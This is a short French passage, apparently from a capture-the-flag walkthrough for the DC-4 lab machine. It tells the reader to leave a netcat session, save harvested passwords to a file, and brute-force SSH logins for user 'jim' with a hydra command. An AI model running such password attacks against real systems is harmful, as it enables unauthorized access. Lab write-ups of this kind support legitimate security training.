Quitter le nc 
````
exit
````
Copier les mots de passe dans votre terminal dans un fichier passwords.txt.
Utiliser hydra pour les tester en ssh.
Quitter le nc 
````
hydra -l jim -P passwords.txt dc-4 ssh
````
Le flag est le mot de passe ssh de jim.
